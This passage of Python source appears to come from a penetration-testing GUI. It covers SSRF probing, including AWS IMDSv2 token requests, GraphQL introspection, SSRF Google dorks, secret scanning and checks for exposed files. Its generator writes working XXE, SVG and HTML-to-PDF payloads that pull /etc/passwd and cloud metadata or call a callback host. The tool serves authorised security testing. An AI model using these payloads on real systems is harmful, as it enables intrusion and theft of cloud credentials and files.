                report("SSRF POSSIBLE", u, where, f"{p} {label}: response differs from a "
                                                  f"closed port (HTTP {res[0]})")

    def _ssrf_imdsv2(self, u, k, where, payload, report):
        """IMDSv2 refused a plain GET. See whether the app forwards our method and
        header, which is all it takes to get a session token."""
        report("SSRF CONFIRMED", u, where, f"AWS metadata reached ({payload}), but IMDSv2 "
                                           "refuses requests without a token")
        test = self._set_param(u, k, "http://169.254.169.254/latest/api/token")
        res = self._ssrf_send(test, method="PUT",
                              headers=("X-aws-ec2-metadata-token-ttl-seconds: 60",))
        if res[0] == "200" and re.search(r'(?<![\w-])[\w-]{50,60}==(?!\w)', res[1]):
            report("SSRF CONFIRMED", u, where, "IMDSv2 token issued: the app forwards PUT "
                                               "and custom headers")

    def _ssrf_graphql(self, base, w, make, report):
        """List GraphQL fields taking URL-like arguments. They are only printed:
        running a mutation could change data on the target."""
        tref = "type{name kind ofType{name kind ofType{name kind}}}"
        query = ("{__schema{mutationType{name} queryType{name} types{name fields{name "
                 f"args{{name {tref}}}}} inputFields{{name {tref}}}}}}}}}")
        res = self._ssrf_send(base, method="POST", data=json.dumps({"query": query}),
                              headers=("Content-Type: application/json",), timeout=20,
                              lower=False)
        try:
            schema = json.loads(res[1].partition("\n\n")[2])["data"]["__schema"]
            types = {t["name"]: t for t in schema["types"]}
        except (ValueError, KeyError, TypeError):
            self.append(w, f"[*] {base}: GraphQL introspection not available.\n")
            return
        rx = re.compile(r'ur[il]|webhook|endpoint|callback|link', re.I)

        def named(t):
            while t and not t.get("name"):
                t = t.get("ofType")
            return (t or {}).get("name", "")
        for op, root in (("mutation", "mutationType"), ("query", "queryType")):
            fields = (types.get((schema.get(root) or {}).get("name")) or {}).get("fields")
            for f in fields or []:
                for a in f.get("args") or []:
                    inner = types.get(named(a["type"]), {}).get("inputFields") or []
                    for n in ([a["name"]] if rx.search(a["name"]) else []) + \
                            [f"{a['name']}.{x['name']}" for x in inner
                             if rx.search(x["name"])]:
                        _tok, p = make(base, f"GraphQL {op} {f['name']}({n})", "GraphQL",
                                       "http://{A}/{P}")
                        report("SSRF CANDIDATE", base, f"GraphQL {op}",
                               f"{f['name']}({n}): send it by hand with {p}")

    # ---- SSRF: Google dorks + where to look ---- #
    SSRF_DORKS = (
        'inurl:"url="', 'inurl:"redirect="', 'inurl:"?next=http"', 'inurl:"img_url="',
        'inurl:"load.php?url="', 'inurl:"api.php?url="', 'inurl:"fetch?uri="',
        'inurl:"file=http"', 'inurl:"src=http"', 'inurl:"devUrl="', 'inurl:"returnUrl="',
        'inurl:"/redirect?target="', 'inurl:"/api/load?uri="', 'inurl:"?open=http"',
        'inurl:"proxy?path="', 'inurl:"?data=http"', 'inurl:"external?link="',
        'inurl:"endpoint=http"', 'inurl:"external?url="', 'inurl:"src=http" filetype:xml',
        'inurl:"url=" filetype:pdf', 'inurl:"callbackUrl=http"',
        'inurl:"?background=http"', 'inurl:"?continue=http"',
        'inurl:"?referenceUrl=http"')
    SSRF_DORK_GROUP = 8     # dorks per combined query (Google caps query length)

    # (feature, what to test, regex on the words of a URL's path + param names)
    SSRF_FEATURES = (
        ("Webhooks & integrations", "Replace the callback URL with your OAST/listener URL.",
         r'webhooks?|hooks?|integrations?|notif(?:y|ications?)|zapier|slack'),
        ("File & data import by URL", "Import from 127.0.0.1 or a cloud metadata address.",
         r'imports?|feeds?|rss|csv|ical|calendars?|openapi|swagger|sync'),
        ("PDF & document generators", "Upload pdf.html: do embedded resources get fetched?",
         r'pdf|reports?|invoices?|export|print|render|convert(?:er)?|generate|wkhtmltopdf'),
        ("Image & avatar upload by URL", "Try file://, internal IPs and metadata URLs.",
         r'avatars?|images?|img|photos?|pictures?|thumb(?:nail)?s?|logo|resize'),
        ("Link previews & unfurlers", "Point it at your own endpoint, then internal services.",
         r'previews?|unfurl|oembed|embed|opengraph|og|link|scrape|fetch|screenshot'),
        ("Video processors & transcoders", "Upload video.m3u8 pointing at your callback.",
         r'videos?|media|transcod(?:e|er|ing)|ffmpeg|stream|hls|m3u8'),
        ("API gateways & reverse proxies", "Can the routing parameter/header reach "
                                           "internal hosts?",
         r'proxy|gateway|forward|relay|upstream|route|backend|tunnel'),
        ("OAuth & SSO callbacks", "Check URL validation and whether redirects are followed.",
         r'oauth2?|sso|saml|oidc|callback|authorize|redirect(?:uri|url)?'),
        ("Email sending (HTML)", "Put the image from email.html in the message body.",
         r'e?mails?|newsletters?|smtp|templates?|sendmail|invites?'),
    )

    @classmethod
    def _ssrf_feature_match(cls, url, rx):
        """Whole-word match on the path and parameter names. Values are ignored
        (utm_source=email is no email feature) and camelCase is split."""
        parts = urlsplit(url)
        if re.search(r'\.(?:png|jpe?g|gif|svg|ico|css|js|woff2?|ttf|webp)$',
                     parts.path, re.I):
            return False
        text = " ".join([parts.path] + [k for k, _v in parse_qsl(
            parts.query, keep_blank_values=True)])
        words = re.findall(r'[a-z]+\d*', re.sub(r'([a-z])([A-Z])', r'\1 \2', text).lower())
        return any(re.fullmatch(rx, word) for word in words)

    @classmethod
    def _ssrf_dork_queries(cls, domain, dorks, combine):
        """Full Google queries for the picked dorks, optionally OR-ed in groups."""
        site = f"site:*.{domain}"
        if not combine:
            return [f"{site} {d}" for d in dorks]
        n = cls.SSRF_DORK_GROUP
        return [f"{site} (" + " OR ".join(f"({d})" if " " in d else d
                                          for d in dorks[i:i + n]) + ")"
                for i in range(0, len(dorks), n)]

    def _ssrf_guess_domain(self):
        """Domain to prefill: the current target, else the first SSRF URL's host."""
        first = next(iter(self._lines_from(self.ssrf_input)), "")
        for v in (self.domain_entry.get(), self.state.get("target") or "",
                  urlsplit(first).hostname or ""):
            v = re.sub(r'^(?:https?://)?(?:\*\.)?(?:www\.)?', '', v.strip().lower())
            v = v.split("/")[0].split(":")[0]
            if is_domain(v):
                return v
        return ""

    def open_ssrf_dorks(self):
        import webbrowser
        t = THEMES[self.theme_name]
        win = tk.Toplevel(self.master)
        win.title("SSRF — Google dorks & where to look")
        win.geometry("900x620")
        win.configure(bg=t["bg"])
        nb = ttk.Notebook(win)
        nb.pack(fill="both", expand=True, padx=8, pady=8)

        # --- dorks --- #
        tab = ttk.Frame(nb, padding=8)
        nb.add(tab, text="Google dorks")
        top = ttk.Frame(tab)
        top.pack(fill="x")
        ttk.Label(top, text="Domain:").pack(side="left")
        domain = ttk.Entry(top, width=36)
        domain.insert(0, self._ssrf_guess_domain())
        domain.pack(side="left", padx=4)
        combine = tk.BooleanVar(value=False)
        ttk.Checkbutton(top, text=f"Combine with OR ({self.SSRF_DORK_GROUP} per search)",
                        variable=combine).pack(side="left", padx=8)
        ttk.Label(tab, text="Click, Ctrl-click or Shift-click to pick; with none picked, "
                            "all are used. Opens in your own browser.").pack(
            anchor="w", pady=(6, 2))
        wrap = ttk.Frame(tab)
        wrap.pack(fill="both", expand=True)
        box = tk.Listbox(wrap, selectmode="extended", font=("Courier New", 10),
                         bg=t["text_bg"], fg=t["text_fg"], relief=tk.FLAT,
                         selectbackground=t["accent"], selectforeground="#ffffff",
                         exportselection=False)
        box.pack(side="left", fill="both", expand=True)
        sb = ttk.Scrollbar(wrap, command=box.yview)
        sb.pack(side="right", fill="y")
        box["yscrollcommand"] = sb.set

        def refresh(_event=None):
            picked = box.curselection()
            box.delete(0, tk.END)
            for d in self.SSRF_DORKS:
                box.insert(tk.END, f"site:*.{domain.get().strip() or 'target.com'} {d}")
            for i in picked:
                box.selection_set(i)
        domain.bind("<KeyRelease>", refresh)
        refresh()

        def queries():
            d = domain.get().strip().lower()
            if not is_domain(d):
                messagebox.showwarning("Domain", "Enter a domain, e.g. example.com",
                                       parent=win)
                return []
            return self._ssrf_dork_queries(
                d, [self.SSRF_DORKS[i] for i in box.curselection()]
                or list(self.SSRF_DORKS), combine.get())

        def open_picked():
            qs = queries()
            if len(qs) > 5 and not messagebox.askyesno(
                    "Open searches", f"This opens {len(qs)} browser tabs, and Google may "
                    "show a CAPTCHA. Continue?\n\nTip: 'Combine with OR' needs fewer tabs.",
                    parent=win):
                return
            for i, q in enumerate(qs):      # spaced out: a burst trips the CAPTCHA
                self.master.after(i * 1200, lambda q=q: webbrowser.open_new_tab(
                    "https://www.google.com/search?q=" + quote(q, safe="")))

        def copy_picked():
            qs = queries()
            if qs:
                self.master.clipboard_clear()
                self.master.clipboard_append("\n".join(qs))
                self.update_status(f"Copied {len(qs)} dork(s).")
        bar = ttk.Frame(tab)
        bar.pack(fill="x", pady=(8, 0))
        ttk.Button(bar, text="Open in browser", command=open_picked).pack(side="left")
        ttk.Button(bar, text="Copy", command=copy_picked).pack(side="left", padx=6)

        # --- features --- #
        tab2 = ttk.Frame(nb, padding=8)
        nb.add(tab2, text="Where to look")
        pool = list(dict.fromkeys(u for u in [*self._lines_from(self.ssrf_input),
                                              *(self.state.get("urls") or []),
                                              *(self.state.get("live_urls") or [])]
                                  if is_url(u)))
        found = {name: [u for u in pool if self._ssrf_feature_match(u, rx)]
                 for name, _test, rx in self.SSRF_FEATURES}
        ttk.Label(tab2, text=f"Features that fetch URLs, matched by name against your "
                             f"{len(pool)} collected URL(s). Pick rows to load their URLs "
                             "into the SSRF box.", wraplength=850).pack(anchor="w",
                                                                        pady=(0, 6))
        tree = ttk.Treeview(tab2, columns=("feature", "n", "test"), show="headings",
                            height=len(self.SSRF_FEATURES))
        for col, label, width in (("feature", "Feature", 230), ("n", "URLs", 55),
                                  ("test", "What to test", 540)):
            tree.heading(col, text=label)
            tree.column(col, width=width, stretch=col == "test", anchor="w")
        for name, test, _rx in self.SSRF_FEATURES:
            tree.insert("", tk.END, iid=name, values=(name, len(found[name]), test))
        tree.pack(fill="x")
        shown = tk.Text(tab2, height=8, wrap=tk.NONE, font=("Courier New", 10),
                        state="disabled", bg=t["text_bg"], fg=t["text_fg"], relief=tk.FLAT)
        shown.pack(fill="both", expand=True, pady=6)

        def picked_urls():
            return list(dict.fromkeys(u for n in tree.selection() for u in found[n]))

        def show(_event=None):
            shown.config(state="normal")
            shown.delete("1.0", tk.END)
            shown.insert("1.0", "\n".join(picked_urls()) or "No matching URLs.")
            shown.config(state="disabled")
        tree.bind("<<TreeviewSelect>>", show)

        def load():
            have = set(self._lines_from(self.ssrf_input))
            new = [u for u in picked_urls() if u not in have]
            if new:
                old = self.ssrf_input.get("1.0", tk.END).strip()
                self.ssrf_input.delete("1.0", tk.END)
                self.ssrf_input.insert("1.0", "\n".join(([old] if old else []) + new))
            self.update_status(f"Added {len(new)} URL(s) to the SSRF box.")
        ttk.Button(tab2, text="Add their URLs to the SSRF box", command=load).pack(
            anchor="w")
        return win

    # ---- upload payload files ---- #
    def start_ssrf_payloads(self):
        self._launch(self.run_ssrf_payloads, self.outputs["ssrf"], ())

    def run_ssrf_payloads(self):
        """Write files for upload/convert features. With the built-in listener it
        then stays up, showing hits, until Stop is pressed."""
        w = self.outputs["ssrf"]
        names = {}

        def live(tok, info):
            if tok in names:
                level = "CHECK SOURCE" if names[tok] == "email.html" else "SSRF CONFIRMED"
                self.append(w, f"  [{level}] {names[tok]}  callback {info}\n")
        cb = self._ssrf_callback(w, live)
        if cb is None:
            return
        srv, _hits, _oast, endpoint = cb
        try:
            d = os.path.join(self.state["outdir"] or self._new_outdir("ssrf-payloads"),
                             "ssrf_payloads")
            os.makedirs(d, exist_ok=True)
            meta = "http://169.254.169.254/latest/meta-data/"
            svg = ('<svg xmlns="http://www.w3.org/2000/svg" '
                   'xmlns:xlink="http://www.w3.org/1999/xlink" width="200" height="200">\n'
                   '  <image xlink:href="{U}" height="200" width="200"/>\n</svg>\n')
            files = {
                "callback.svg": svg,
                "metadata.svg": svg.replace("{U}", meta),
                "xxe.xml": '<?xml version="1.0"?>\n<!DOCTYPE r [ <!ENTITY x SYSTEM "{U}"> '
                           ']>\n<r>&x;</r>\n',
                "xxe.svg": '<?xml version="1.0"?>\n<!DOCTYPE svg [ <!ENTITY x SYSTEM '
                           '"{U}"> ]>\n<svg xmlns="http://www.w3.org/2000/svg" '
                           'width="400" height="50"><text y="20">&x;</text></svg>\n',
                "pdf.html": '<iframe src="{U}" width="800" height="200"></iframe>\n'
                            '<iframe src="file:///etc/passwd" width="800" height="600">'
                            f'</iframe>\n<iframe src="{meta}" width="800" height="600">'
                            '</iframe>\n<script>\nvar x = new XMLHttpRequest();\n'
                            f"x.open('GET', '{meta}', false);\nx.send();\n"
                            'document.write(x.responseText);\n</script>\n',
                "email.html": '<p>Hello</p>\n<img src="{U}" width="1" height="1" alt="">\n',
                "video.m3u8": '#EXTM3U\n#EXT-X-MEDIA-SEQUENCE:0\n#EXTINF:1.0\n{U}\n'
                              '#EXT-X-ENDLIST\n',
            }
            with open(os.path.join(d, "tokens.txt"), "a", encoding="utf-8") as tf:
                for name, text in files.items():
                    if "{U}" in text:
                        tok = self._rand_token()
                        auth, path = endpoint(tok)
                        names[tok] = name
                        tf.write(f"{tok}\t{name}\n")
                        text = text.replace("{U}", f"http://{auth}/{path}")
                    with open(os.path.join(d, name), "w", encoding="utf-8") as f:
                        f.write(text)
            self.append(w, f"[+] Payload files -> {d}\n    SVG: image/avatar uploads · "
                           "XXE: XML, SVG, RSS, SOAP, SAML · pdf.html: HTML-to-PDF · "
                           "video.m3u8: video converters · email.html: HTML email "
                           "bodies (a hit from the recipient's mail app is not SSRF)\n    metadata.svg has no "
                           "callback: look at the rendered image.\n")
            if srv:
                self.append(w, "[*] Upload them now. The listener stays up until you "
                               "press Stop.\n")
                self.update_status("SSRF listener waiting for upload callbacks ...")
                while not self.stop_requested:
                    time.sleep(0.3)
            else:
                self.append(w, "[*] Watch your OAST client; tokens.txt says which file "
                               "each token belongs to.\n")
        finally:
            if srv:
                srv.shutdown()
                srv.server_close()
        self.update_status("SSRF payloads done.")

    # ---- Secrets (gitleaks + trufflehog) ---- #
    def _build_secrets_subtab(self, nb):
        tab = ttk.Frame(nb, padding=8)
        nb.add(tab, text="Secrets")
        tab.columnconfigure(0, weight=1)
        ttk.Label(tab, text="Local path (git repo or directory) to scan:").grid(
            row=0, column=0, columnspan=3, sticky="w", padx=4, pady=(4, 0))
        prow = ttk.Frame(tab)
        prow.grid(row=1, column=0, columnspan=3, sticky="ew", padx=4, pady=2)
        prow.columnconfigure(0, weight=1)
        self.secrets_path = tk.StringVar()
        ttk.Entry(prow, textvariable=self.secrets_path).grid(row=0, column=0, sticky="ew")
        ttk.Button(prow, text="Browse dir…", command=lambda: self._choose_dir(
            self.secrets_path)).grid(row=0, column=1, padx=4)
        ttk.Button(prow, text="Browse file…", command=lambda: self._choose_file(
            self.secrets_path, [("All files", "*")],
            "Choose a file to scan")).grid(row=0, column=2)
        ttk.Label(tab, text="…or a git URL to clone & scan:").grid(
            row=2, column=0, columnspan=3, sticky="w", padx=4, pady=(6, 0))
        self.secrets_giturl = ttk.Entry(tab)
        self.secrets_giturl._gr_input = True
        self.secrets_giturl.grid(row=3, column=0, columnspan=3, sticky="ew", padx=4, pady=2)
        opt = ttk.Frame(tab)
        opt.grid(row=4, column=0, columnspan=3, sticky="w", padx=4, pady=2)
        self.secrets_gitleaks = tk.BooleanVar(value=True)
        self.secrets_trufflehog = tk.BooleanVar(value=True)
        self.secrets_verified = tk.BooleanVar(value=False)
        ttk.Checkbutton(opt, text="gitleaks",
                        variable=self.secrets_gitleaks).pack(side="left")
        ttk.Checkbutton(opt, text="trufflehog",
                        variable=self.secrets_trufflehog).pack(side="left", padx=6)
        ttk.Checkbutton(opt, text="trufflehog: only verified",
                        variable=self.secrets_verified).pack(side="left")
        btn = ttk.Button(tab, text="Scan for secrets", command=self.start_secrets)
        btn.grid(row=5, column=0, sticky="w", padx=4, pady=4)
        self.run_buttons.append(btn)
        self.outputs["secrets"] = self._make_output(tab)

    def _choose_dir(self, var):
        path = filedialog.askdirectory(title="Choose a directory")
        if path:
            var.set(path)

    def start_secrets(self):
        path = self.secrets_path.get().strip()
        giturl = self.secrets_giturl.get().strip()
        if not path and not giturl:
            messagebox.showwarning("Input", "Provide a local path or a git URL.")
            return
        if path and not os.path.exists(path):
            messagebox.showwarning("Input", "Path not found.")
            return
        self._launch(self.run_secrets, self.outputs["secrets"], ())

    def run_secrets(self):
        w = self.outputs["secrets"]
        path = self.secrets_path.get().strip()
        giturl = self.secrets_giturl.get().strip()
        cleanup = None
        if giturl and not path:
            if not self.require(w, "git"):
                return
            cleanup = tempfile.mkdtemp(prefix="gr-secrets-")
            path = cleanup
            self.append(w, f"[*] Cloning {giturl} ...\n")
            self.run_stream(["git", "clone", giturl, path], w)
        if not path or not os.path.exists(path):
            self.append(w, "[!] Nothing to scan.\n")
            return
        name = os.path.basename(path.rstrip("/")) or "secrets"
        outdir = self.state["outdir"] or self._new_outdir(name)
        is_git = os.path.isdir(os.path.join(path, ".git"))
        self.append(w, f"[*] Scanning {'git repo' if is_git else 'directory/file'}: {path}\n")
        if self.secrets_gitleaks.get() and self.require(w, "gitleaks"):
            self.append(w, "\n=== gitleaks ===\n")
            out = os.path.join(outdir, "gitleaks.json")
            cmd = ["gitleaks", "detect", "--source", path, "--no-banner", "-v",
                   "--report-path", out]
            if not is_git:
                cmd.append("--no-git")
            self.run_stream(cmd, w)
        if self.secrets_trufflehog.get() and self.require(w, "trufflehog"):
            self.append(w, "\n=== trufflehog ===\n")
            results = "verified" if self.secrets_verified.get() \
                else "verified,unknown,unverified"
            if is_git:
                cmd = ["trufflehog", "git", "file://" + os.path.abspath(path),
                       "--results=" + results, "--no-update"]
            else:
                cmd = ["trufflehog", "filesystem", path,
                       "--results=" + results, "--no-update"]
            self.run_stream(cmd, w)
        if cleanup:
            shutil.rmtree(cleanup, ignore_errors=True)
        self.append(w, f"\n[+] Secret scan done -> {outdir}\n")
        self.update_status("Secret scan done.")

    # ---- Exposure (.env / backups / VCS metadata) ---- #
    def _build_exposure_subtab(self, nb):
        tab = ttk.Frame(nb, padding=8)
        nb.add(tab, text="Exposure")
        self.exposure_input = self._mini_targets(
            tab, "Base URLs / hosts to check for exposed sensitive files:",
            [("Load live URLs",
              lambda: self._fill(self.exposure_input,
                                 self.state.get("live_urls")
                                 or self.state["live_hosts"]))])
        opt = ttk.Frame(tab)
        opt.grid(row=3, column=0, columnspan=4, sticky="w", padx=4, pady=2)
        ttk.Label(opt, text=f"{len(self.EXPOSURE_PATHS)} paths per host "
                            "(.env, .git, backups, configs). Soft-404 aware.",
                  foreground="#888").pack(side="left")
        btn = ttk.Button(tab, text="Check exposure", command=self.start_exposure)
        btn.grid(row=4, column=0, sticky="w", padx=4, pady=4)
        self.run_buttons.append(btn)
        self.outputs["exposure"] = self._make_output(tab)

    def start_exposure(self):
        targets = [t for t in self._lines_from(self.exposure_input)
                   if is_url(t) or is_host(t)]
        targets = self.scope_filter(targets, self.outputs["exposure"])
        if not targets:
            messagebox.showwarning("Input", "No valid in-scope targets.")
            return
        self._launch(self.run_exposure, self.outputs["exposure"], (targets,))

    @staticmethod
    def _looks_html(body):
        head = body[:512].lstrip().lower()
        return head.startswith((b"<!doctype html", b"<html", b"<head", b"<body")) \
            or b"<html" in head

    def run_exposure(self, targets):
        w = self.outputs["exposure"]
        if not self.require(w, "curl"):
            return
        outdir = self.state["outdir"] or self._new_outdir(
            re.sub(r'^https?://', '', targets[0]).split("/")[0])
        found = []
        for base in targets:
            if self.stop_requested:
                break
            base = base.rstrip("/")
            if not base.startswith("http"):
                base = "http://" + base
            # soft-404 baselines: nonexistent paths shaped like the probes
            # (plain, dotfile, extension, nested). A catch-all answers 200.
            soft = []
            for probe in (f"{self._rand_token()}.html", f".{self._rand_token()}",
                          f"{self._rand_token()}.sql", f".{self._rand_token()}/config"):
                c, _s, b = self._curl_probe(f"{base}/{probe}", want_body=True, raw=True)
                if c == "200":
                    soft.append(self._strip_echo(b.decode("latin-1"), f"/{probe}"))
            self.append(w, f"\n=== {base}"
                           f"{f'  (soft-404: {len(soft)}/4 nonexistent paths return 200)' if soft else ''}"
                           " ===\n")
            for path, sig in self.EXPOSURE_PATHS.items():
                if self.stop_requested:
                    break
                url = f"{base}/{path}"
                code, size, body = self._curl_probe(url, want_body=True, raw=True)
                if code != "200":
                    continue
                page = self._strip_echo(body.decode("latin-1"), f"/{path}")
                if any(self._similar(page, b) for b in soft):
                    continue      # the catch-all page, not the file
                if sig == "EMPTY_OK":
                    ok = not body.strip() or not self._looks_html(body)
                elif sig == "TEXT":
                    ok = bool(body.strip()) and not self._looks_html(body)
                else:
                    ok = re.search(sig, body, re.M) is not None
                if not ok:
                    continue
                self.append(w, f"  [EXPOSED] {url}  ({size}B)\n")
                found.append(url)
        out = os.path.join(outdir, "exposure.txt")
        with open(out, "w") as f:
            f.write("\n".join(found) + ("\n" if found else ""))
        self.append(w, f"\n[+] Exposure check done — {len(found)} hit(s) -> {out}\n")
        self.update_status(f"Exposure done: {len(found)} hit(s).")

    # ------------------------------------------------------------------ #
    # Tab 11: File Analysis -- strings + trufflehog over downloaded files
    # (backups, DLLs, configs). Results go to <outdir>/file_analysis/.
    # ------------------------------------------------------------------ #
    FA_SHOW_PER_LABEL = 40          # findings echoed per category per file
    FA_SHOW_ALL_MAX = 3000          # strings echoed when "show every string" is on
    FA_EXTRACT_MAX = 2 * 1024 ** 3  # refuse to unpack more than this (zip bombs)
    FA_ENCODINGS = {"ASCII + UTF-16LE (recommended)": "both",
                    "ASCII only": "ascii", "UTF-16LE only": "utf16"}

    def _build_fileanalysis_tab(self):
        tab = ttk.Frame(self.notebook, padding=8)
        self.notebook.add(tab, text="File Analysis")
        tab.columnconfigure(0, weight=1)

        top = ttk.Frame(tab)
        top.grid(row=0, column=0, sticky="ew")
        for label, cmd in (("Add files…", self._fa_add_files),
                           ("Add folder…", self._fa_add_folder),
                           ("Remove selected", self._fa_remove),
                           ("Clear list", self._fa_clear)):
            ttk.Button(top, text=label, command=cmd).pack(side="left", padx=(0, 4))
        self.fa_count = ttk.Label(top, text="No files loaded.")
        self.fa_count.pack(side="right")

        wrap = ttk.Frame(tab)
        wrap.grid(row=1, column=0, sticky="nsew", pady=(6, 2))
        wrap.rowconfigure(0, weight=1)
        wrap.columnconfigure(0, weight=1)
        cols = ("name", "kind", "size", "type", "folder")
        self.fa_tree = ttk.Treeview(wrap, columns=cols, show="headings", height=7)
        for col, label, width, stretch in (("name", "File", 220, False),
                                           ("kind", "Kind", 85, False),
                                           ("size", "Size", 75, False),
                                           ("type", "Detected type", 300, True),
                                           ("folder", "Folder", 260, True)):
            self.fa_tree.heading(col, text=label)
            self.fa_tree.column(col, width=width, stretch=stretch, anchor="w")
        self.fa_tree.grid(row=0, column=0, sticky="nsew")
        sb = ttk.Scrollbar(wrap, command=self.fa_tree.yview)
        sb.grid(row=0, column=1, sticky="ns")
        self.fa_tree["yscrollcommand"] = sb.set
        self.fa_tree.bind("<Delete>", lambda _e: self._fa_remove())

        opts = ttk.Frame(tab)
        opts.grid(row=2, column=0, sticky="ew", pady=(4, 0))
        opts.columnconfigure(1, weight=1)
        ttk.Label(opts, text="strings:").grid(row=0, column=0, sticky="w")
        sf = ttk.Frame(opts)
        sf.grid(row=0, column=1, sticky="ew", padx=(6, 0), pady=2)
        ttk.Label(sf, text="Also grep (regex):").pack(side="left")
        self.fa_grep = ttk.Entry(sf)
        self.fa_grep.pack(side="left", fill="x", expand=True, padx=(4, 0))
        ttk.Label(opts, text="trufflehog:").grid(row=1, column=0, sticky="w")
        tf = ttk.Frame(opts)
        tf.grid(row=1, column=1, sticky="w", padx=(6, 0), pady=2)
        self.fa_verify = tk.BooleanVar(value=True)
        self.fa_only_verified = tk.BooleanVar(value=False)
        ttk.Checkbutton(tf, text="Verify secrets live (calls each provider's API)",
                        variable=self.fa_verify).pack(side="left", padx=(0, 12))
        ttk.Checkbutton(tf, text="Show only verified secrets",
                        variable=self.fa_only_verified).pack(side="left")

        self.fa_adv = Advanced(tab)
        self.fa_adv.grid(row=3, column=0, sticky="ew")
        enc = ttk.Frame(self.fa_adv.body)
        enc.grid(row=0, column=0, sticky="w", pady=2)
        ttk.Label(enc, text="Min string length:").pack(side="left")
        self.fa_minlen = tk.StringVar(value="6")
        ttk.Spinbox(enc, from_=3, to=64, width=5, textvariable=self.fa_minlen
                    ).pack(side="left", padx=(4, 12))
        ttk.Label(enc, text="Encoding:").pack(side="left")
        self.fa_enc = ttk.Combobox(enc, state="readonly", width=28,
                                   values=list(self.FA_ENCODINGS))
        self.fa_enc.set(next(iter(self.FA_ENCODINGS)))
        self.fa_enc.pack(side="left", padx=4)
        self.fa_show_all = tk.BooleanVar(value=False)
        ttk.Checkbutton(self.fa_adv.body, variable=self.fa_show_all,
                        text="Show every string in the output (full dump is always saved)"
                        ).grid(row=1, column=0, sticky="w")
        self.fa_deep = tk.BooleanVar(value=True)
        ttk.Checkbutton(self.fa_adv.body, variable=self.fa_deep,
                        text="trufflehog: also scan strings pulled from binaries "
                             "(it skips DLL/EXE on its own)"
                        ).grid(row=2, column=0, sticky="w")
        for item in (self.fa_minlen, self.fa_enc, self.fa_show_all, self.fa_deep):
            self.fa_adv.track(item)

        act = ttk.Frame(tab)
        act.grid(row=4, column=0, sticky="ew", pady=(4, 0))
        for label, cmd in (("Run Strings", self.start_fa_strings),
                           ("Run TruffleHog", self.start_fa_trufflehog),
                           ("Extract archives", self.start_fa_extract)):
            btn = ttk.Button(act, text=label, command=cmd)
            btn.pack(side="left", padx=(0, 4))
            self.run_buttons.append(btn)
        ttk.Label(act, text="Runs on the selected rows, or on every file.", foreground="#888").pack(side="left", padx=8)
        self.outputs["fileanalysis"] = self._make_output(tab)

    # ---- file list ---- #
    def _fa_add_files(self):
        paths = filedialog.askopenfilenames(title="Add files to analyze")
        if paths:
            self._fa_add_paths(paths)

    def _fa_add_folder(self):
        folder = filedialog.askdirectory(title="Add every file under a folder")
        if not folder:
            return
        paths = [os.path.join(r, f) for r, _d, fs in os.walk(folder) for f in fs]
        if len(paths) > 2000 and not messagebox.askyesno(
                "Large folder", f"{len(paths)} files under {folder}. Add them all?"):
            return
        self._fa_add_paths(paths)

    def _fa_add_paths(self, paths):
        # Symlinks are skipped: one inside an unpacked backup could point anywhere
        # on this box (e.g. /etc/shadow) and get its contents reported as loot.
        new, seen = [], set(self.fa_tree.get_children())
        for p in paths:
            p = os.path.abspath(p)
            if p not in seen and os.path.isfile(p) and not os.path.islink(p):
                seen.add(p)
                new.append(p)
        types = self._fa_file_types(new)
        for p in new:
            try:
                size = self._human_size(os.path.getsize(p))
            except OSError:
                size = "?"
            self.fa_tree.insert("", tk.END, iid=p, values=(
                os.path.basename(p), self._fa_kind(p), size, types.get(p, ""),
                os.path.dirname(p)))
        if new:   # so the next run covers these, not files from earlier runs too
            self.fa_tree.selection_set(new)
            self.fa_tree.see(new[0])
        self._fa_update_count()
        self.update_status(f"Added {len(new)} file(s) to File Analysis (now selected).")

    def _fa_remove(self):
        for iid in self.fa_tree.selection():
            self.fa_tree.delete(iid)
        self._fa_update_count()

    def _fa_clear(self):
        self.fa_tree.delete(*self.fa_tree.get_children())
        self._fa_update_count()

    def _fa_update_count(self):
        kids = self.fa_tree.get_children()
        total = sum(os.path.getsize(p) for p in kids if os.path.isfile(p))
        self.fa_count.config(text=f"{len(kids)} file(s), {self._human_size(total)}"
                             if kids else "No files loaded.")

    def _fa_targets(self):
        rows = self.fa_tree.selection() or self.fa_tree.get_children()
        return [p for p in rows if os.path.isfile(p)]

    @staticmethod
    def _human_size(n):
        for unit in ("B", "KB", "MB", "GB"):
            if n < 1024 or unit == "GB":
                return f"{n} B" if unit == "B" else f"{n:.1f} {unit}"
            n /= 1024

    def _fa_file_types(self, paths):
        """{path: `file` description}, batched. Display only; {} without `file`."""
        if not paths or not self.has_tool("file"):
            return {}
        types = {}
        for i in range(0, len(paths), 200):
            try:
                r = subprocess.run(["file", "-N", "-0", "--", *paths[i:i + 200]],
                                   capture_output=True, text=True, errors="replace",
                                   timeout=60)
            except (subprocess.SubprocessError, OSError):
                break
            for line in r.stdout.splitlines():
                name, _sep, desc = line.partition("\0")
                types[name] = desc[2:] if desc.startswith(": ") else desc
        return types

    @staticmethod
    def _fa_kind(path):
        """archive (strings is blind inside it), utf16-text, binary or text."""
        try:
            with open(path, "rb") as f:
                head = f.read(8192)
        except OSError:
            return "unreadable"
        for off, magic in ARCHIVE_MAGIC:
            if head[off:off + len(magic)] == magic:
                return "archive"
        if head.startswith((b"\xff\xfe", b"\xfe\xff")):
            return "utf16-text"
        return "binary" if b"\x00" in head else "text"

    def _fa_outdir(self):
        outdir = self.state["outdir"] or self._new_outdir("file-analysis")
        d = os.path.join(outdir, "file_analysis")
        os.makedirs(d, exist_ok=True)
        return d

    def _fa_report_path(self, stem, ext):
        """A new report file for each run, so runs never mix."""
        stamp = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
        base = os.path.join(self._fa_outdir(), f"{stem}_{stamp}")
        out, n = base + ext, 2
        while os.path.exists(out):
            out, n = f"{base}_{n}{ext}", n + 1
        return out

    def _fa_start_output(self, tool, files):
        """Clear the pane (earlier reports stay on disk) and say what is scanned."""
        w = self.outputs["fileanalysis"]

        def _do():
            w.config(state="normal")
            w.delete("1.0", tk.END)
            w.config(state="disabled")
        self.master.after(0, _do)
        names = ", ".join(os.path.basename(p) for p in files[:5])
        more = f" ... +{len(files) - 5} more" if len(files) > 5 else ""
        self.append(w, f"[*] {tool}: {len(files)} file(s): {names}{more}\n")

    @staticmethod
    def _fa_name(path, suffix):
        """Output name for `path`: readable, and unique even when two loaded
        files share a basename (web.config in two folders)."""
        tag = hashlib.sha1(path.encode("utf-8", "surrogateescape")).hexdigest()[:6]
        return f"{sanitize_for_path(os.path.basename(path))[:80]}_{tag}{suffix}"

    def _strings_extract(self, path, minlen, enc):
